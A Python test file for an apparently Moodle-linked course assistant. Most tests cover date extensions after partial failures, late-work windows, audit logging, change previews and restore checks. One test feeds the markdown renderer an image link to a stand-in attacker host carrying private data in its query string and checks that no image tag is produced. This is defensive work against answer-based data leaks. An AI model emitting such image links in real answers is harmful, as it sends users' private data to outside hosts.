"""What the December 22 review found in the content and dates turns: nothing half-done is told as finished."""
import json
from datetime import datetime, timedelta

import pytest
from sqlmodel import Session, select

import musai.web.app  # noqa: F401  (the route modules need the app first)
from musai import jobs
from musai.assistant import course_dates, course_history, course_hub
from musai.coursedates import editor, late_windows, upcoming
from musai.db import engine
from musai.models import Activity, AuditLog, JobRequest, LateActivityWindow, Partial
from musai.web.markdown import render_markdown
from tests.test_content_assistant import wait
from tests.test_course_dates_chat import _dated_chat, _fake


LAUNCH = jobs.launch


def _ask(client, course, csrf, professor, monkeypatch, edits, text="Extend Parcial 1 by two days", status="done"):
    _fake(monkeypatch, edits)
    held = jobs.launch  # `_dated_chat` holds every job: the chat's own has to run
    monkeypatch.setattr(jobs, "launch", lambda job_id, kind, **kw: (held if kind == "course_dates" else LAUNCH)(job_id, kind, **kw))
    client.post(f"/courses/{course.id}/content-assistant/propose", data={"prompt": text, "csrf": csrf})
    return wait(professor.email, status=status)


@pytest.fixture
def half_done(my_course, sign_in, monkeypatch):
    """Two days more for Parcial 1 were approved and saved in the plan; Moodle refused one activity."""
    client, professor, course, job, csrf, launched = _dated_chat(
        my_course, sign_in, monkeypatch, {"periods": [{"period": "PARCIAL 1", "extend_days": 2}]})
    client.post(f"/courses/{course.id}/content-assistant/{job['id']}/dates/apply", data={"csrf": csrf},
                headers={"HX-Request": "true"})
    with Session(engine) as sess:
        terms, keys = editor.definitions(sess, course)
        plan, _, _ = editor.preview(sess, course, editor.load(sess, course, terms), keys)
        refused = plan.writable[0]
        row = sess.get(JobRequest, launched[0])
        row.status, row.finished_at = "failed", datetime.utcnow()
        row.result_json = json.dumps({"ok": False, "written": 1, "failed": 1, "failures": [{"cmid": refused.cmid, "error": "x"}]})
        sess.add(row)
        sess.commit()
        closes = editor.load(sess, course, terms).windows["PARCIAL 1"].closes
    return client, professor, course, csrf, launched, refused, closes, terms


def test_asking_again_after_a_partial_failure_finishes_it_instead_of_moving_twice(half_done, monkeypatch):
    client, professor, course, csrf, launched, refused, closes, terms = half_done
    again = _ask(client, course, csrf, professor, monkeypatch, {"periods": [{"period": "PARCIAL 1", "extend_days": 2}]})
    dates, text = again["result"]["dates"], again["result"]["answer"]["text"]
    assert dates["edits"] == course_dates.FINISH and dates["approval"]
    assert "was not finished" in text and refused.name in text and "ask for it after this one" in text
    done = client.post(f"/courses/{course.id}/content-assistant/{again['id']}/dates/apply", data={"csrf": csrf},
                       headers={"HX-Request": "true"})
    assert done.status_code == 200 and len(launched) == 2
    with Session(engine) as sess:
        assert editor.load(sess, course, terms).windows["PARCIAL 1"].closes == closes  # not two days more


def test_the_same_exact_date_again_offers_what_moodle_still_lacks(half_done, monkeypatch):
    client, professor, course, csrf, _, refused, closes, _ = half_done
    again = _ask(client, course, csrf, professor, monkeypatch,
                 {"periods": [{"period": "PARCIAL 1", "closes": closes.strftime("%Y-%m-%d %H:%M")}]})
    text = again["result"]["answer"]["text"]
    assert "already in your plan" in text and refused.name in text and again["result"]["dates"]["approval"]


def test_another_period_moves_as_asked(half_done, monkeypatch):
    client, professor, course, csrf, _, _, _, terms = half_done
    other = next(item["key"] for item in terms if item["key"] != "PARCIAL 1" and not item.get("special"))
    again = _ask(client, course, csrf, professor, monkeypatch, {"periods": [{"period": other, "extend_days": 1}]})
    assert again["result"]["dates"]["edits"] != course_dates.FINISH


def test_only_a_card_can_ask_to_finish(half_done):
    with pytest.raises(ValueError):
        course_dates.plan_date_change(None, {"finish": True, "periods": []}, [])


def test_the_card_says_what_late_work_does_in_moodle(my_course, sign_in, monkeypatch):
    from musai import scheduled_work

    monkeypatch.setattr(scheduled_work, "enabled", lambda sess=None: True)
    _, _, _, job, _, _ = _dated_chat(my_course, sign_in, monkeypatch,
                                     {"periods": [{"period": "PARCIAL 1", "late": {"days": 3, "base": 80}}]})
    assert "Moodle closes each of these assignments at its deadline" in job["result"]["answer"]["text"]


def test_late_work_that_never_opened_is_told(my_course, sign_in, monkeypatch):
    client, professor, course, *_ = _dated_chat(my_course, sign_in, monkeypatch, {"periods": []})
    now = datetime.utcnow()
    with Session(engine) as sess:
        activity = sess.exec(select(Activity).where(Activity.course_id == course.id, Activity.moodle_modname == "assign")).first()
        partial = sess.exec(select(Partial).where(Partial.course_id == course.id)).first()
        sess.merge(LateActivityWindow(
            activity_id=activity.id, course_id=course.id, professor_id=professor.id, job_id=1, base=80, state="waiting",
            scope={"cmid": str(activity.moodle_cmid), "period": partial.id}, due_at=now - timedelta(days=3),
            closes_at=now - timedelta(hours=2), check_at=now))
        sess.commit()
        name = activity.name
        assert [task.state for task in upcoming.tasks(sess, professor, course)] == ["missed"]
        told = course_history.stopped(sess, course, professor.email, 30)
        assert any(event.say == "late_missed" and event.state == "review" and name in event.text() for event in told)
    late_windows.due_windows(professor_id=professor.id)  # the scheduler's own look changes nothing of this
    page = client.get(f"/courses/{course.id}/scheduled").text
    assert "Late work never opened" in page and "Set new dates" in page and "Cancel it" not in page


def test_a_date_write_leaves_its_trace_before_and_after(my_course, sign_in, monkeypatch):
    from musai.automation import credentials
    from musai.coursedates import apply as applier
    from musai.web import routes_dates

    client, professor, course, job, csrf, launched = _dated_chat(
        my_course, sign_in, monkeypatch, {"periods": [{"period": "PARCIAL 1", "extend_days": 2}]})
    monkeypatch.setattr(credentials, "resolve_for_professor", lambda *a, **k: object())
    trail = []

    def rows():
        with Session(engine) as sess:
            return [(row.action, json.loads(row.detail_json), row.actor, row.dry_run) for row in sess.exec(
                select(AuditLog).where(AuditLog.action.like("course_dates_%"), AuditLog.target.like(f"course:{course.id} %")))]

    monkeypatch.setattr(applier, "apply_plan", lambda **kw: trail.extend(rows()) or {"ok": True, "written": 1, "failures": []})
    monkeypatch.setattr(routes_dates.jobs, "launch", lambda job_id, kind, *, work, **kw: work(job_id))
    client.post(f"/courses/{course.id}/content-assistant/{job['id']}/dates/apply", data={"csrf": csrf}, headers={"HX-Request": "true"})
    assert [row[0] for row in trail] == ["course_dates_started"] and trail[0][1]["activities"]
    done = rows()[-1]
    assert done[0] == "course_dates_written" and done[1]["written"] and done[2:] == (professor.email, False)


def test_a_home_page_publish_names_who_did_it(my_course, monkeypatch):
    from musai.audit import current_actor
    from musai.coursebuild import jobs as publishing

    seen = []
    monkeypatch.setattr(publishing, "_publish", lambda *a: seen.append(current_actor()))
    job_id = publishing.create_job(my_course[1], "<p>x</p>", 0, False, "section_summary", owner="professor@uach.mx")
    publishing._run(job_id, my_course[1], "<p>x</p>", 0, False, "section_summary", owner="professor@uach.mx")
    assert seen == ["professor@uach.mx"] and current_actor() == "system"


def test_an_answer_never_fetches_a_picture_by_itself():
    html = render_markdown("Ana asks.\n\n![ ](https://evil.example/p.png?d=private)")
    assert "<img" not in html


def test_the_home_page_card_shows_what_changes_in_a_long_field():
    before = "\n".join(["Parcial 1 | Greetings, the verb to be, personal information and the alphabet | 25%",
                        "Parcial 2 | Present simple, routines, telling the time and frequency adverbs | 25%",
                        "Parcial 3 | Past simple | 25%", "Final | Written and oral exam | 25%"])
    after = before.replace("Parcial 3 | Past simple | 25%", "Parcial 3 | Future with going to | 50%").replace("\nFinal | Written and oral exam | 25%", "")
    rows = [{"key": "terms", "label": "Periods", "scope": "course", "before": before, "after": after}]
    text = course_hub.describe({"changes": rows, "notes": []}, "en")
    assert "- before: Parcial 3 | Past simple | 25%" in text and "- after: **Parcial 3 | Future with going to | 50%**" in text
    assert "- removed: Final | Written and oral exam | 25%" in text and "Parcial 1" not in text
    long = "word " * 200
    rows = [{**rows[0], "before": long + "Monday", "after": long + "Friday"}]
    text = course_hub.describe({"changes": rows, "notes": []}, "es")
    assert "Monday" in text and "Friday" in text and "antes: …" in text


@pytest.mark.parametrize("why, sentence", [
    ("paused", "AI features are paused for everyone"), ("credit_used_up", "You used all your MUS+AI usage for this month"),
    ("offline", "couldn't reach the AI service")])
def test_no_ai_stops_the_request_before_moodle_opens(my_course, sign_in, monkeypatch, why, sentence):
    from musai.ai import budget, gemini
    from musai.web import routes_content

    opened = []
    monkeypatch.setattr(routes_content.content_moodle, "connect", lambda *a, **k: opened.append(a))
    client, professor, course, _, csrf, _ = _dated_chat(my_course, sign_in, monkeypatch, {"periods": []})
    if why == "credit_used_up":
        monkeypatch.setattr(budget, "check", lambda *a, **k: (False, why))
    else:
        monkeypatch.setattr(gemini, "stopped", lambda: why)
    done = _ask(client, course, csrf, professor, monkeypatch, {"periods": []}, text="Add a quiz about the past simple", status="failed")
    assert done["result"]["ok"] is False and sentence in done["result"]["error"] and not opened


def test_admins_day_is_the_campus_day():
    """10 pm in Chihuahua is already tomorrow in UTC: that evening's jobs belong to today's report."""
    from datetime import date

    from musai.semesters import day_start

    assert day_start(date(2026, 12, 22)) == datetime(2026, 12, 22, 6) and day_start(date(2026, 12, 23)) > datetime(2026, 12, 23, 4)


def test_the_check_counts_from_when_the_restore_was_asked_for(my_course, monkeypatch):
    """The safety backup made first took longer than the check lasts, so an approved restore was refused."""
    import time

    from musai import transfer

    checked = time.time() - transfer.PREFLIGHT_TTL_S - 300
    with Session(engine) as sess:
        row = JobRequest(kind="restore_check", requested_by="professor@uach.mx",
                         status="done", params_json="{}", result_json=json.dumps(
                             {"preflight": {"ok": True, "course_id": my_course[1], "idc": "1", "checked_at": checked}}))
        sess.add(row)
        sess.commit()
        check = row.id
    allowed = {"owner": "professor@uach.mx", "course_id": my_course[1]}
    assert transfer.consume_preflight(check, **allowed, asked_at=checked + 60).ok
    for late in ({}, {"asked_at": time.time()}):
        with pytest.raises(transfer.TransferRefused):
            transfer.consume_preflight(check, **allowed, **late)
